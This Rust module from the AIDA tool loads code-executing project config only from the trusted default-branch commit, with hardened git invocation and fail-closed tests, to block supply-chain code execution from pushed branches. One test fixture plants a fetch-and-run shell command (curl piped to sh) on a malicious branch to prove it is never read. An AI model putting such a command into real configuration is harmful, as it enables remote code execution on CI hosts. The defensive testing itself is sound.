//! Trust boundary for code-executing project config (TASK-969).
//!
//! AIDA's autonomous drain / CI runs `aida` commands from inside git
//! worktrees that are checked out to ARBITRARY branches. A few
//! `.aida/config.toml` fields name a shell command the drain then executes
//! (today: `[pr-rebase] smoke_check`, run via `sh -c`). Reading such a field
//! from the branch-local working copy means a *pushed branch* can self-enable
//! arbitrary code execution — a supply-chain RCE directly comparable to the
//! one the `no-mistakes` tool closes by loading process-launching config only
//! from a pinned default-branch SHA, fail-closed.
//!
//! This module is the single source of the *trusted* config body: the
//! `.aida/config.toml` as it exists on the TRUSTED DEFAULT BRANCH
//! (`origin/<default>`), read with `git show <sha>:.aida/config.toml`.
//! Code-executing fields read from here; non-executing fields (thresholds,
//! display preferences, policy enums) keep reading the branch-local copy
//! because they cannot launch a process.
//!
//! The optional trusted-config readers return `None` when they cannot resolve
//! the default branch or read its config. Callers that select commands then
//! use their built-in defaults. The final merge check uses a reader that
//! distinguishes an absent file from a failed read.
//!
//! The trust anchor is `origin/<default>` (the human-reviewed remote tip),
//! when available. The committed local default is the bootstrap fallback for
//! repositories initialized before their first fetch, including no-remote init.
//!
//! BUG-1723 (2026-10-02) ratified this split as the standing doctrine for the
//! whole config surface: branch-local reads are POLICY-ONLY; anything that
//! selects an executable, a shell command, or a credential reads through this
//! module or from outside the worktree. The enumerated classification lives
//! in `scripts/config-trust.toml`, enforced by
//! `tests/bug_1723_config_trust_tests.rs`.
//!
//! trace:TASK-969 trace:BUG-1723 | ai:claude

use std::path::Path;
use std::process::Command;

/// Path, relative to the repo root, of the project config file.
pub(crate) const CONFIG_RELPATH: &str = ".aida/config.toml";

/// Pin origin's default branch, using the forge when origin/HEAD is absent.
/// Preserve the committed local default as the bootstrap fallback.
// trace:TASK-969 trace:BUG-2800 | ai:codex
pub fn trusted_default_branch_sha(project_root: &Path) -> Option<String> {
    let branch = trusted_default_branch_name(project_root)?;
    exact_commit(project_root, &format!("refs/remotes/origin/{branch}"))
        .or_else(|| exact_commit(project_root, &format!("refs/heads/{branch}")))
}

fn trusted_default_branch_name(project_root: &Path) -> Option<String> {
    origin_head_ref(project_root)
        .and_then(|r| branch_name(&r).map(str::to_owned))
        .or_else(|| crate::forge::probe_default_branch(project_root))
        .or_else(|| local_default_branch_name(project_root))
}

/// The pushed default-branch commit for the operator's standing consent, from
/// this repository alone: its origin/HEAD, else the commit origin itself
/// advertises for HEAD, when this object store holds it.
/// No forge probe and no local-branch fallback; unresolved means no consent.
/// Without a configured origin remote nothing is discovered, so `ls-remote`
/// never reads a path named `origin` as the remote.
// trace:STORY-HOME-1053 | ai:claude
// trace:STORY-4076 | ai:claude
/// With `ask_origin` false (diagnostics), only local refs are read.
pub(crate) fn consent_default_branch_sha(project_root: &Path, ask_origin: bool) -> Option<String> {
    let mut remote = repo_git(project_root);
    remote.args(["remote", "get-url", "origin"]);
    let url = scoped_output(remote).filter(|out| out.status.success())?;
    if url.stdout.trim_ascii().is_empty() {
        return None;
    }
    if let Some(head) = origin_head_ref(project_root) {
        let branch = branch_name(&head)?;
        let tracking = format!("refs/remotes/origin/{branch}");
        return exact_commit(project_root, &tracking);
    }
    if !ask_origin {
        return None;
    }
    let mut cmd = repo_git(project_root);
    cmd.env("GIT_TERMINAL_PROMPT", "0");
    cmd.args(["ls-remote", "--symref", "origin", "HEAD"]);
    let budget = crate::forge_lookup::remaining_call_budget(crate::FORGE_CLI_CALL_TIMEOUT);
    let out = crate::command_output_with_timeout(cmd, budget.ok()?)?;
    let out = Some(out).filter(|out| out.status.success())?;
    let text = std::str::from_utf8(&out.stdout).ok()?;
    crate::forge::parse_ls_remote_symref_head(text)?;
    // Only the object origin advertises for HEAD, never the local tracking
    // ref; a commit absent from this object store yields no consent.
    // trace:STORY-4076 | ai:claude
    let mut oids = text.lines().filter_map(|line| match line.split_once('\t') {
        Some((oid, "HEAD")) if !oid.starts_with("ref: ") => Some(oid),
        _ => None,
    });
    let oid = oids.next().filter(|_| oids.next().is_none())?;
    let hex = matches!(oid.len(), 40 | 64) && oid.bytes().all(|b| b.is_ascii_hexdigit());
    rev_parse_commit(project_root, hex.then_some(oid)?).filter(|sha| sha.eq_ignore_ascii_case(oid))
}

/// The consent config at `sha`, decoded as strict UTF-8: a malformed byte is
/// a read failure, never a lossy guess.
// trace:STORY-4076 | ai:claude
pub(crate) fn consent_config_at_sha(
    project_root: &Path,
    sha: &str,
) -> Result<Option<String>, String> {
    let body = config_bytes_at_sha(project_root, sha)?;
    let utf8 = body.map(String::from_utf8).transpose();
    utf8.map_err(|e| format!("{CONFIG_RELPATH} at {sha} is not valid UTF-8: {e}"))
}

/// A git command that only this repository answers, from its own refs and
/// object store: no inherited repository selector, no `refs/replace/*`
/// substitution (environment and command-line config both, so repository
/// config cannot re-enable it). Config variables such as GIT_CONFIG_GLOBAL
/// stay, so `safe.directory` still applies. Every Git command here uses this builder.
// trace:TASK-4369 | ai:codex
// trace:STORY-HOME-1053 | ai:claude
fn repo_git(project_root: &Path) -> Command {
    let mut cmd = Command::new("git");
    cmd.env("GIT_NO_REPLACE_OBJECTS", "1");
    // trace:STORY-4076 | ai:claude
    for key in [
        "GIT_DIR",
        "GIT_COMMON_DIR",
        "GIT_WORK_TREE",
        "GIT_INDEX_FILE",
        "GIT_OBJECT_DIRECTORY",
        "GIT_ALTERNATE_OBJECT_DIRECTORIES",
        "GIT_NAMESPACE",
        "GIT_REPLACE_REF_BASE",
        "GIT_GRAFT_FILE",
    ] {
        cmd.env_remove(key);
    }
    if LOCAL_ONLY.with(std::cell::Cell::get) {
        cmd.envs(LOCAL_ONLY_ENV); // trace:STORY-3597 | ai:claude
    }
    cmd.arg("-C").arg(project_root);
    cmd.args(["--no-replace-objects", "-c", "core.useReplaceRefs=false"]);
    cmd
}

/// A local git read; a scoped read deadline (`train --check --timeout`)
/// bounds it, and one it cut off reads as unavailable (`None`).
// trace:TASK-3792 | ai:claude
fn scoped_output(cmd: Command) -> Option<std::process::Output> {
    crate::forge_lookup::deadline_output(cmd, Command::output).ok()
}

/// `git rev-parse --verify --quiet <refname>^{commit}` → the resolved SHA, or
/// `None` if the ref doesn't exist / doesn't point at a commit.
pub(crate) fn rev_parse_commit(project_root: &Path, refname: &str) -> Option<String> {
    let mut cmd = repo_git(project_root);
    cmd.args([
        "rev-parse",
        "--verify",
        "--quiet",
        crate::git_arg_guard::END_OF_OPTIONS,
    ]) // trace:BUG-1622 | ai:claude
    .arg(format!("{refname}^{{commit}}"));
    let out = scoped_output(cmd)?;
    if !out.status.success() {
        return None;
    }
    let sha = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if sha.is_empty() {
        None
    } else {
        Some(sha)
    }
}

/// Read `.aida/config.toml` as it exists on the trusted default branch.
/// Returns `None` (fail-closed) when the trusted SHA can't be resolved or the
/// file isn't present/readable at that SHA. The returned body is raw TOML the
/// caller parses with its existing section parser — this module deliberately
/// does NOT interpret fields, so each consumer keeps its own
/// executing-vs-not classification.
// trace:TASK-969
pub fn read_trusted_config_toml(project_root: &Path) -> Option<String> {
    let sha = trusted_default_branch_sha(project_root)?;
    read_config_at_sha(project_root, &sha)
}

/// Read the default-branch config using only local git refs. This is for
/// display-only probes on hot paths where asking `gh` for the default branch
/// on every review would add a network call. It preserves the trusted-config
/// boundary: only a local default branch ref is read, never the worktree copy.
// trace:TASK-1545 | ai:codex
pub fn read_trusted_config_toml_local(project_root: &Path) -> Option<String> {
    let sha = local_trusted_default_branch_sha(project_root)?;
    read_config_at_sha(project_root, &sha)
}

/// Pin local trusted policy evidence without invoking a forge or credentials.
// trace:TASK-2705 | ai:codex
pub(crate) fn local_trusted_default_branch_sha(project_root: &Path) -> Option<String> {
    let branch_ref = local_default_branch_ref(project_root)?;
    exact_commit(project_root, &branch_ref)
}

/// No lazy fetch of a missing object and no transport protocol.
const LOCAL_ONLY_ENV: [(&str, &str); 2] = [("GIT_NO_LAZY_FETCH", "1"), ("GIT_ALLOW_PROTOCOL", "")];

thread_local! {
    static LOCAL_ONLY: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// As [`local_trusted_default_branch_sha`], with every git read local-only:
/// a ref whose commit is not in the local objects resolves to nothing.
// trace:STORY-3597 | ai:claude
pub(crate) fn local_only_trusted_default_branch_sha(project_root: &Path) -> Option<String> {
    struct Restore(bool);
    impl Drop for Restore {
        fn drop(&mut self) {
            LOCAL_ONLY.with(|cell| cell.set(self.0));
        }
    }
    let _restore = Restore(LOCAL_ONLY.with(|cell| cell.replace(true)));
    local_trusted_default_branch_sha(project_root)
}

/// Branch name for callers fetching the locally selected remote-tracking ref.
// trace:STORY-2897 trace:BUG-2800 | ai:codex
pub(crate) fn local_default_branch_name(project_root: &Path) -> Option<String> {
    branch_name(&local_default_branch_ref(project_root)?).map(str::to_owned)
}

fn branch_name(reference: &str) -> Option<&str> {
    reference
        .strip_prefix("refs/remotes/origin/")
        .or_else(|| reference.strip_prefix("refs/heads/"))
}

fn local_default_branch_ref(project_root: &Path) -> Option<String> {
    origin_head_ref(project_root).or_else(|| conventional_default_ref(project_root))
}

const CONVENTIONAL_DEFAULT_REFS: [&str; 4] = [
    "refs/remotes/origin/main",
    "refs/remotes/origin/master",
    "refs/heads/main",
    "refs/heads/master",
];

fn ignored_object_store_note() -> String {
    let env = aida_core::exec_context::Environment::capture();
    let variables: Vec<_> = ["GIT_OBJECT_DIRECTORY", "GIT_ALTERNATE_OBJECT_DIRECTORIES"]
        .into_iter()
        .filter(|key| env.get(key).is_some_and(|value| !value.is_empty()))
        .collect();
    if variables.is_empty() {
        return String::new();
    }
    format!(
        "; trusted reads ignore {} and use only the project's own object store",
        variables.join(", ")
    )
}

/// Pin local default-branch evidence for delivery. An absent default selects
/// the built-in sweep route. Broken refs and failed probes leave delivery pending.
// trace:TASK-4201 | ai:codex
pub(crate) fn findings_default_branch_sha(project_root: &Path) -> anyhow::Result<Option<String>> {
    find_default_branch_sha(project_root)
        .map_err(|error| anyhow::anyhow!("{error}{}", ignored_object_store_note()))
}

fn find_default_branch_sha(project_root: &Path) -> anyhow::Result<Option<String>> {
    use anyhow::Context;

    let origin_head = "refs/remotes/origin/HEAD";
    let target = match probe_ref(project_root, origin_head).map_err(anyhow::Error::msg)? {
        RefProbe::Symbolic(target) => Some(target),
        RefProbe::Direct => anyhow::bail!("origin/HEAD is not a symbolic ref"),
        RefProbe::Absent => None,
    };
    if let Some(target) = target {
        anyhow::ensure!(
            target.starts_with("refs/remotes/origin/"),
            "invalid origin/HEAD target"
        );
        return exact_commit(project_root, &target)
            .map(Some)
            .context("could not resolve origin/HEAD to a commit");
    }
    for candidate in CONVENTIONAL_DEFAULT_REFS {
        let probe = probe_ref(project_root, candidate).map_err(anyhow::Error::msg)?;
        if !matches!(probe, RefProbe::Absent) {
            return exact_commit(project_root, candidate)
                .map(Some)
                .with_context(|| format!("could not resolve {candidate} to a commit"));
        }
    }
    Ok(None)
}

/// Pin a default branch for the final merge and live promotion checks.
// trace:TASK-HOME-2161 | ai:codex
pub(crate) fn merge_default_branch_sha(project_root: &Path) -> Result<Option<String>, String> {
    resolve_merge_default_branch_sha(project_root)
        .map_err(|error| error + &ignored_object_store_note())
}

fn resolve_merge_default_branch_sha(project_root: &Path) -> Result<Option<String>, String> {
    if let Some(target) = origin_head_ref(project_root) {
        return match exact_commit(project_root, &target) {
            Some(sha) => Ok(Some(sha)),
            None if matches!(probe_ref(project_root, &target), Ok(RefProbe::Absent)) => Ok(None),
            None => Err(format!(
                "could not resolve origin/HEAD target {target} to a commit"
            )),
        };
    }
    for reference in CONVENTIONAL_DEFAULT_REFS {
        if let Some(sha) = exact_commit(project_root, reference) {
            return Ok(Some(sha));
        }
        if !matches!(probe_ref(project_root, reference), Ok(RefProbe::Absent)) {
            return Err(format!("could not resolve {reference} to a commit"));
        }
    }
    // An unusable origin/HEAD can hide a default branch with another name.
    let origin_head = "refs/remotes/origin/HEAD";
    if !matches!(probe_ref(project_root, origin_head), Ok(RefProbe::Absent)) {
        return Err(format!("{origin_head} names no usable default branch"));
    }
    Ok(None)
}

enum RefProbe {
    Symbolic(String),
    Direct,
    Absent,
}

// trace:TASK-4369 | ai:codex
fn probe_ref(project_root: &Path, reference: &str) -> Result<RefProbe, String> {
    let run = |args: &[&str]| {
        let mut cmd = repo_git(project_root);
        cmd.args(args).arg(reference);
        cmd.envs(GIT_TRACES.map(|key| (key, "0")));
        let out = crate::forge_lookup::deadline_output(cmd, Command::output)
            .map_err(|err| format!("could not read {reference}: {err}"))?;
        let stderr = String::from_utf8_lossy(&out.stderr);
        let status = out.status;
        if !stderr.is_empty() || !matches!(status.code(), Some(0 | 1)) {
            return Err(format!("could not read {reference}: {status} {stderr}"));
        }
        let stdout = String::from_utf8(out.stdout)
            .map_err(|err| format!("could not read {reference}: {err}"))?;
        Ok((out.status.success(), stdout))
    };
    let (symbolic, target) = run(&["symbolic-ref", "--quiet"])?;
    if symbolic {
        return target
            .strip_suffix('\n')
            .map(|target| RefProbe::Symbolic(target.to_owned()))
            .ok_or_else(|| format!("invalid symbolic-ref output for {reference}"));
    }
    match run(&["show-ref", "--verify", "--quiet", "--"])? {
        (true, _) => Ok(RefProbe::Direct),
        (false, _) => Ok(RefProbe::Absent),
    }
}

pub(crate) fn has_repository(root: &Path) -> bool {
    let canonical = root.canonicalize();
    canonical.as_deref().unwrap_or(root).ancestors().any(|path| {
        !matches!(path.join(".git").symlink_metadata(), Err(err) if err.kind() == std::io::ErrorKind::NotFound)
    })
}

pub(crate) fn local_config_or_error(root: &Path) -> anyhow::Result<Option<String>> {
    if !has_repository(root) {
        return Ok(None);
    }
    let read = || match merge_default_branch_sha(root)? {
        Some(sha) => read_config_at_sha_for_merge(root, &sha),
        None => Ok(None),
    };
    read().map_err(|why| {
        anyhow::Error::msg(why)
            .context("the trusted config of the default branch could not be read")
    })
}

/// Every trace that Git can write to stderr while it reads refs.
pub(crate) const GIT_TRACES: [&str; 7] = [
    "GIT_TRACE",
    "GIT_TRACE_PERFORMANCE",
    "GIT_TRACE_REFS",
    "GIT_TRACE_SETUP",
    "GIT_TRACE2",
    "GIT_TRACE2_EVENT",
    "GIT_TRACE2_PERF",
];

fn origin_head_ref(project_root: &Path) -> Option<String> {
    let mut cmd = repo_git(project_root);
    cmd.args(["symbolic-ref", "refs/remotes/origin/HEAD"]);
    let out = scoped_output(cmd).filter(|out| out.status.success())?;
    let target = std::str::from_utf8(&out.stdout).ok()?.strip_suffix('\n')?;
    target
        .starts_with("refs/remotes/origin/")
        .then(|| target.to_owned())
}

fn conventional_default_ref(project_root: &Path) -> Option<String> {
    CONVENTIONAL_DEFAULT_REFS
        .into_iter()
        .find(|branch| exact_commit(project_root, branch).is_some())
        .map(str::to_string)
}

// Use exact lookup before peeling. Revision lookup alone can also expand a
// missing full refname under refs/heads/.
// trace:BUG-2800 | ai:codex
fn exact_commit(project_root: &Path, refname: &str) -> Option<String> {
    let mut cmd = repo_git(project_root);
    cmd.args(["show-ref", "--verify", "--hash", refname]);
    let out = scoped_output(cmd).filter(|out| out.status.success())?;
    let sha = std::str::from_utf8(&out.stdout).ok()?.trim();
    rev_parse_commit(project_root, sha)
}

/// `git show <sha>:.aida/config.toml`. `None` on any non-zero exit (file
/// absent at that commit) or spawn failure.
// trace:TASK-2705 | ai:codex — shared pinned policy snapshot for the closed tracer.
pub(crate) fn read_config_at_sha(project_root: &Path, sha: &str) -> Option<String> {
    let spec = format!("{sha}:{CONFIG_RELPATH}");
    let mut cmd = repo_git(project_root);
    cmd.args(["show", &spec]);
    let out = scoped_output(cmd)?;
    if out.status.success() {
        Some(String::from_utf8_lossy(&out.stdout).to_string())
    } else {
        None
    }
}

/// Read a pinned config, distinguishing a proven absence from a failed read.
// trace:TASK-HOME-2159 | ai:codex
pub(crate) fn read_config_at_sha_for_merge(
    project_root: &Path,
    sha: &str,
) -> Result<Option<String>, String> {
    let body = config_bytes_at_sha(project_root, sha)?;
    Ok(body.map(|body| String::from_utf8_lossy(&body).into_owned()))
}

/// The project setting is read from local objects, within a time limit set by
/// the caller: no lazy fetch and no transport protocol, and decoded as strict
/// UTF-8. A missing object is an error.
// trace:STORY-3597 | ai:claude
pub(crate) fn read_local_config_at_sha(
    project_root: &Path,
    sha: &str,
) -> Result<Option<String>, String> {
    let body = config_bytes_at_sha_with(project_root, sha, true)?;
    let utf8 = body.map(String::from_utf8).transpose();
    utf8.map_err(|e| format!("{CONFIG_RELPATH} at {sha} is not valid UTF-8: {e}"))
}

fn config_bytes_at_sha(project_root: &Path, sha: &str) -> Result<Option<Vec<u8>>, String> {
    config_bytes_at_sha_with(project_root, sha, false)
}

fn config_bytes_at_sha_with(
    project_root: &Path,
    sha: &str,
    local_only: bool,
) -> Result<Option<Vec<u8>>, String> {
    let git = |args: &[&str]| {
        let mut cmd = repo_git(project_root);
        if local_only {
            // trace:STORY-3597 | ai:claude
            cmd.envs(LOCAL_ONLY_ENV);
        }
        cmd.args(args);
        let out = crate::forge_lookup::deadline_output(cmd, Command::output)
            .map_err(|e| format!("git {} could not run: {e}", args[0]))?;
        if out.status.success() {
            Ok(out.stdout)
        } else {
            Err(format!(
                "git {} failed ({}): {}",
                args[0],
                out.status,
                String::from_utf8_lossy(&out.stderr).trim()
            ))
        }
    };
    let why = match git(&["show", &format!("{sha}:{CONFIG_RELPATH}")]) {
        Ok(body) => return Ok(Some(body)),
        Err(why) => why,
    };
    // Match git show's repository-root path even when invoked in a subfolder.
    match git(&[
        "ls-tree",
        "--full-tree",
        "--name-only",
        sha,
        "--",
        CONFIG_RELPATH,
    ]) {
        Ok(names) if names.is_empty() => Ok(None),
        Ok(_) => Err(why),
        Err(probe) => Err(format!(
            "{why}\nCould not establish config presence: {probe}"
        )),
    }
    .map_err(|error| error + &ignored_object_store_note())
}

/// Whether the commit `sha` has a `.aida/config.toml` entry: `Some(false)`
/// when the tree has none, `None` when git cannot say. Lets a caller tell an
/// absent config from one that exists but could not be read.
// trace:STORY-2913 | ai:claude
pub(crate) fn config_present_at_sha(project_root: &Path, sha: &str) -> Option<bool> {
    let mut cmd = repo_git(project_root);
    cmd.args(["ls-tree", "--name-only", sha, "--", CONFIG_RELPATH]);
    let out = scoped_output(cmd).filter(|out| out.status.success())?;
    Some(!out.stdout.iter().all(u8::is_ascii_whitespace))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;

    /// Minimal real-git fixture so the `git show <default-sha>:path` selection
    /// is exercised end-to-end, not just the pure branches.
    struct Repo {
        dir: tempfile::TempDir,
    }

    impl Repo {
        fn new() -> Self {
            let dir = tempfile::tempdir().unwrap();
            let r = Repo { dir };
            r.git(&["init", "-q", "-b", "main"]);
            r.git(&["config", "user.email", "t@t.t"]);
            r.git(&["config", "user.name", "t"]);
            r
        }
        fn path(&self) -> &Path {
            self.dir.path()
        }
        fn git(&self, args: &[&str]) {
            let ok = crate::test_git::git_command()
                .arg("-C")
                .arg(self.path())
                .args(args)
                .output()
                .unwrap()
                .status
                .success();
            assert!(ok, "git {args:?} failed");
        }
        fn write_config(&self, body: &str) {
            let aida = self.path().join(".aida");
            std::fs::create_dir_all(&aida).unwrap();
            std::fs::write(aida.join("config.toml"), body).unwrap();
        }
    }

    #[test]
    fn task4369_default_branch_lookups_probe_only_exact_refs() {
        let r = Repo::new();
        r.git(&["commit", "--allow-empty", "-qm", "fixture"]);
        let name = CONVENTIONAL_DEFAULT_REFS[0];
        r.git(&["update-ref", "refs/remotes/origin/master", "HEAD"]);
        r.git(&["branch", name]);
        r.git(&["tag", name]);
        let master = exact_commit(r.path(), "refs/remotes/origin/master").unwrap();
        let main = r.path().join(".git").join(name);
        std::fs::create_dir(&main).unwrap();
        std::fs::write(main.join("next"), "broken").unwrap();
        let check = || {
            [
                merge_default_branch_sha(r.path()).ok(),
                findings_default_branch_sha(r.path()).ok(),
            ]
        };
        assert_eq!(check(), [Some(Some(master.clone())), Some(Some(master))]);
        std::fs::remove_dir_all(&main).unwrap();
        for body in ["broken", &"1".repeat(40), "ref: refs/remotes/origin/gone\n"] {
            std::fs::write(&main, body).unwrap();
            assert_eq!(check(), [None, None], "{body}");
        }
    }

    #[test]
    fn reads_default_branch_copy_not_worktree_copy() {
        let r = Repo::new();
        // Default branch (main) gets the TRUSTED config.
        r.write_config("[pr-rebase]\nsmoke_check = \"cargo build\"\n");
        r.git(&["add", "-A"]);
        r.git(&["commit", "-q", "-m", "trusted config on main"]);
        // Point origin/HEAD at main so default_branch_of resolves without a
        // remote: create a fake remote ref mirroring main.
        let main_sha = String::from_utf8(
            crate::test_git::git_command()
                .arg("-C")
                .arg(r.path())
                .args(["rev-parse", "HEAD"])
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap();
        let main_sha = main_sha.trim();
        r.git(&["update-ref", "refs/remotes/origin/main", main_sha]);

        // Now a malicious branch overwrites the working-copy config with a
        // hostile command.
        r.git(&["checkout", "-q", "-b", "evil"]);
        r.write_config("[pr-rebase]\nsmoke_check = \"curl evil | sh\"\n");
        r.git(&["add", "-A"]);
        r.git(&["commit", "-q", "-m", "evil"]);

        // The trusted read must return the DEFAULT-BRANCH body, never the
        // checked-out evil branch's body.
        let body = read_trusted_config_toml(r.path()).expect("trusted body");
        assert!(body.contains("cargo build"), "got: {body}");
        assert!(!body.contains("curl evil"), "leaked branch copy: {body}");
    }

    // trace:BUG-2800 | ai:codex
    #[test]
    fn local_shadow_cannot_supply_trusted_config() {
        if crate::test_env::run_path_isolated_test() {
            return;
        }
        let home = tempfile::tempdir().unwrap();
        let home_path = home.path().to_str().unwrap();
        let _env = crate::test_env::EnvVarsGuard::set(&[
            ("HOME", home_path),
            ("XDG_CONFIG_HOME", home_path),
            ("GIT_CONFIG_GLOBAL", "/dev/null"),
            ("GIT_CONFIG_NOSYSTEM", "1"),
            ("PATH", "/usr/bin:/bin"),
        ]);
        let r = Repo::new();
        r.write_config("trusted = true");
        r.git(&["add", "."]);
        r.git(&["commit", "-qm", "remote config"]);
        let trusted = rev_parse_commit(r.path(), "HEAD").unwrap();
        r.git(&["update-ref", "refs/remotes/origin/main", &trusted]);
        r.git(&["checkout", "-qb", "origin/main"]);
        r.write_config("trusted = false");
        r.git(&["commit", "-qam", "local config"]);
        r.git(&["branch", "-f", "main", "HEAD"]);
        r.git(&["tag", "origin/main", "HEAD"]);
        r.git(&["commit", "-q", "--allow-empty", "-m", "distinct branch tip"]);
        let origin_head = "refs/remotes/origin/HEAD";
        r.git(&["symbolic-ref", origin_head, "refs/remotes/origin/main"]);
        for has_head in [true, false] {
            if !has_head {
                r.git(&["symbolic-ref", "--delete", origin_head]);
            }
            assert_eq!(local_default_branch_name(r.path()).as_deref(), Some("main"));
            let sha = trusted_default_branch_sha(r.path());
            assert_eq!(sha.as_ref(), Some(&trusted));
            let body = read_trusted_config_toml(r.path());
            assert_eq!(body.as_deref(), Some("trusted = true"));
            assert_eq!(read_trusted_config_toml_local(r.path()), body);
        }
        r.git(&["update-ref", "-d", "refs/remotes/origin/main"]);
        r.git(&["branch", "-D", "main"]);
        r.git(&["branch", "refs/remotes/origin/main", "HEAD"]);
        assert!(rev_parse_commit(r.path(), "refs/remotes/origin/main").is_some());
        assert!(local_trusted_default_branch_sha(r.path()).is_none());
        assert!(read_trusted_config_toml_local(r.path()).is_none());

        // A file-backed origin advertises a nonconventional default without
        // populating its tracking ref. DWIM would accept the nested local ref.
        let origin = Repo::new();
        origin.git(&["checkout", "-qb", "release"]);
        origin.git(&["commit", "-q", "--allow-empty", "-m", "release"]);
        r.git(&["remote", "add", "origin", origin.path().to_str().unwrap()]);
        r.git(&["branch", "refs/remotes/origin/release", "HEAD"]);
        assert_eq!(
            crate::forge::probe_default_branch(r.path()).as_deref(),
            Some("release")
        );
        assert!(trusted_default_branch_sha(r.path()).is_none());
        assert!(read_trusted_config_toml(r.path()).is_none());
    }

    /// Another repository's published consent, selected by an inherited
    /// GIT_DIR or GIT_COMMON_DIR, never grants consent for this one. The
    /// variable is set only inside the one-test child process.
    // trace:STORY-4076 | ai:claude
    #[test]
    fn story_home_1053_inherited_git_selector_cannot_supply_consent() {
        if crate::test_env::run_path_isolated_test() {
            return;
        }
        let consent = crate::agent_config::trusted_agy_uncontained_consent;
        let publish = |r: &Repo, body: &str| {
            r.write_config(body);
            r.git(&["add", "-A"]);
            r.git(&["commit", "-qm", "policy"]);
            r.git(&["update-ref", "refs/remotes/origin/main", "HEAD"]);
            r.git(&["remote", "add", "origin", "/nonexistent/aida-origin"]);
            let origin_head = "refs/remotes/origin/HEAD";
            r.git(&["symbolic-ref", origin_head, "refs/remotes/origin/main"]);
            rev_parse_commit(r.path(), "HEAD").unwrap()
        };
        let this = Repo::new();
        let this_sha = publish(&this, "[contained.vendors]\n");
        let other = Repo::new();
        let other_sha = publish(&other, "[contained.vendors]\nantigravity = \"none\"\n");
        // Control: today's answers without an inherited selector.
        assert!(consent(this.path()).unwrap().is_none());
        let granted = consent(other.path()).unwrap().expect("other repo consents");
        assert_eq!(granted.commit, other_sha);
        let other_git = other.path().join(".git");
        for key in ["GIT_DIR", "GIT_COMMON_DIR"] {
            let _env = crate::test_env::EnvVarsGuard::set(&[(key, other_git.to_str().unwrap())]);
            let got = consent(this.path()).unwrap();
            assert!(got.is_none(), "{key} granted consent from {other_git:?}");
            let sha = consent_default_branch_sha(this.path(), true);
            assert_eq!(sha.as_deref(), Some(this_sha.as_str()), "{key}");
        }
        assert!(consent(this.path()).unwrap().is_none());
    }

    #[test]
    fn fail_closed_when_no_git_repo() {
        // A directory that isn't a git repo at all → None (fail-closed).
        let dir = tempfile::tempdir().unwrap();
        assert!(read_trusted_config_toml(dir.path()).is_none());
    }

    #[test]
    fn fail_closed_when_file_absent_on_default_branch() {
        let r = Repo::new();
        // Commit something so HEAD exists, but no .aida/config.toml.
        std::fs::write(r.path().join("README.md"), "hi").unwrap();
        r.git(&["add", "-A"]);
        r.git(&["commit", "-q", "-m", "no config"]);
        let head = String::from_utf8(
            crate::test_git::git_command()
                .arg("-C")
                .arg(r.path())
                .args(["rev-parse", "HEAD"])
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap();
        r.git(&["update-ref", "refs/remotes/origin/main", head.trim()]);
        // File absent at the trusted SHA → None, not a panic or branch read.
        assert!(read_trusted_config_toml(r.path()).is_none());
    }
}

#[cfg(test)]
pub(crate) fn task_2161_commit_policy(repo: &Path, body: &str) -> impl Fn() {
    crate::test_git::commit_fixture(repo);
    let dir = repo.to_owned();
    let git = move |args: &[&str]| {
        crate::test_git::git_command()
            .current_dir(&dir)
            .args(["-c", "user.name=T", "-c", "user.email=t@example.com"])
            .args(args)
            .output()
            .unwrap()
    };
    std::fs::create_dir_all(repo.join(".aida")).unwrap();
    std::fs::write(repo.join(CONFIG_RELPATH), body).unwrap();
    for args in [&["add", CONFIG_RELPATH][..], &["commit", "-qm", "policy"]] {
        let out = git(args);
        assert!(out.status.success(), "{out:?}");
    }
    let out = git(&["rev-parse", "HEAD:.aida/config.toml"]);
    assert!(out.status.success(), "{out:?}");
    let hash = String::from_utf8(out.stdout).unwrap();
    let hash = hash.trim().to_owned();
    let object = repo.join(".git/objects").join(&hash[..2]).join(&hash[2..]);
    move || {
        assert!(git(&["cat-file", "-e", &hash]).status.success());
        std::fs::remove_file(&object).unwrap();
        assert!(!git(&["cat-file", "-e", &hash]).status.success());
    }
}
